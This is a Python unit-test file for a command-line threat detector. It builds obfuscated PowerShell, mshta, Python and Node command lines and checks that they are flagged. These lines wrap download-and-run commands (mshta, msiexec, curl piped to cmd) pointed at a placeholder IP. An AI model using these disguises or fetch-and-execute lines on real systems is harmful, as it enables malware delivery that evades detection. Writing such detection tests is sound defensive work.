# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The disguises of test_disguised_commands.py on the command line of a running program (python -c, node -e, mshta vbscript:, powershell -c),
and commands that fetch something from the internet and run it, hidden in scripts. Nothing is started: the lines are only rated."""
import base64
import re
import unittest

from tests import _env  # noqa: F401
import engine as E
import syscheck as S
from tests.test_disguised_commands import COMMANDS, JS, PY, VBS, cut, level
from tests.test_disguised_scripts import ALL, level as level_of

PSH = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
FETCH = [x.replace('~~', '') for x in ('ms~~hta http://203.0.113.9/a.hta', 'msi~~exec /i http://203.0.113.9/a.msi /qn', 'cu~~rl -s http://203.0.113.9/a.cmd | cmd')]
IEX = 'i~~ex'.replace('~~', '')
# (the ways that do not hide the name of the tool: a program may start msiexec or curl openly)
OPEN = {'as it is', 'Execute', 'in a name', 'through cmd', 'f-string', 'getattr', '__import__', 'a list of words', 'pieces in a list', 'version 2', 'percent', 'ShellExecute, two parts',
        'io.popen', 'long brackets', 'os["execute"]', 'backticks', 'function by its name', '%x', 'q()', 'qx', 'pieces in names', 'put side by side'}


def quoted(x):
    return re.sub(r'(\\*)"', lambda m: m[1] * 2 + '\\"', x)


def shell(t):
    return 'powershell.exe', PSH, 'powershell.exe -c "' + quoted(t) + '"'


LINES = {('python', k): (lambda x, f=f: ('python.exe', r'C:\Python313\python.exe', 'python.exe -c "' + quoted(f(x).replace('\n', '; ')) + '"')) for k, f in PY.items()}
LINES |= {('node', k): (lambda x, f=f: ('node.exe', r'C:\Program Files\nodejs\node.exe', 'node.exe -e "' + quoted(f(x).replace(';\n', '; ')) + '"')) for k, f in JS.items()}
LINES |= {('mshta', k): (lambda x, f=f: ('mshta.exe', r'C:\Windows\System32\mshta.exe', 'mshta.exe vbscript:Execute("' + f(x).replace('\r\n', ':').replace('"', '""') + ':close")')) for k, f in VBS.items() if k != 'Execute'}
LINES |= {('powershell', k): f for k, f in {
    'pieces': lambda x: shell(IEX + ' (' + '+'.join("'" + p.replace("'", "''") + "'" for p in cut(x)) + ')'),
    'backwards': lambda x: shell("$x='" + x[::-1].replace("'", "''") + "'; " + IEX + ' (-join $x[-1..-($x.Length)])'),
    'Replace': lambda x: shell(IEX + " '" + '#'.join(cut(x.replace("'", "''"), 2)) + "'.Replace('#','')"),
    'numbers': lambda x: shell(IEX + ' (-join (' + ','.join(str(ord(c)) for c in x) + '|%{[char]$_}))'),
    'quotes in its name': lambda x: ('powershell.exe', PSH, 'p""owershell.exe "-e""nc" ' + base64.b64encode(x.encode('utf-16-le')).decode()),
}.items()}


def running(name, path, cmd):
    p = dict(name=name, path=path, cmd=cmd, pid=999999, ppid=1, born=0)
    return S.check_process(p, {999999: p})


def stored(cmd):
    r = E.new_result('x')
    S.rate_command(r, cmd)
    return r['level']


class DisguisedLines(unittest.TestCase):
    def test_no_disguise_hides_a_running_command(self):
        for (program, twist), f in LINES.items():
            for x in COMMANDS:
                with self.subTest(program=program, twist=twist, command=x[:12]):
                    self.assertTrue(any(y['level'] in ('medium', 'high', 'critical') for y in running(*f(x))))
                    self.assertNotEqual(stored(f(x)[2]), 'low')

    def test_a_hidden_download_is_found(self):
        for (program, twist), f in LINES.items():
            for x in FETCH if twist not in OPEN else ():
                with self.subTest(program=program, twist=twist, command=x[:7]):
                    self.assertTrue(running(*f(x)))
        for ext, twists in (('vbs', VBS), ('js', JS), ('py', PY), *ALL):
            for twist, f in twists.items():
                for x in FETCH if twist not in OPEN else ():
                    with self.subTest(ext=ext, twist=twist, command=x[:7]):
                        self.assertNotEqual((level_of if ext in dict(ALL) else level)(ext, f(x))[0], 'low')

    def test_everyday_lines_stay_quiet(self):
        for line in (('python.exe', r'C:\Python313\python.exe', 'python.exe -c "print(\\"\\".join([\\"a\\", \\"b\\"]))"'),
                     ('python.exe', r'C:\Python313\python.exe', 'python.exe -c "import subprocess; subprocess.run([\\"cu\\" + \\"rl\\", \\"-O\\", \\"https://example.com/a.zip\\"])"'),
                     ('node.exe', r'C:\Program Files\nodejs\node.exe', 'node.exe -e "eval(\'console.log(process.version, 1 + 1)\')"'),
                     shell("$u = 'https://' + 'example.com/data.json'; irm $u | ConvertTo-Json"),
                     ('schtasks.exe', r'C:\Windows\System32\schtasks.exe', 'schtasks /query /tn Backup /fo LIST'),
                     ('wmic.exe', r'C:\Windows\System32\wbem\wmic.exe', 'wmic os get caption')):
            with self.subTest(line[2]):
                self.assertEqual(running(*line), [])
                self.assertEqual(stored(line[2]), 'low')

    def test_words_of_a_line(self):
        for word, want in (('"a \\"b\\" c"', 'a "b" c'), ('\\"\\"', '""'), ('"a ""b"" c"', 'a "b" c'), ('p""x', 'px'), ('"C:\\a b\\x.exe"', 'C:\\a b\\x.exe'), ('"C:\\a\\\\"', 'C:\\a\\'), ('a\\b', 'a\\b'), ('""', '')):
            with self.subTest(word):
                self.assertEqual(S._argument(word), want)


if __name__ == '__main__':
    unittest.main()
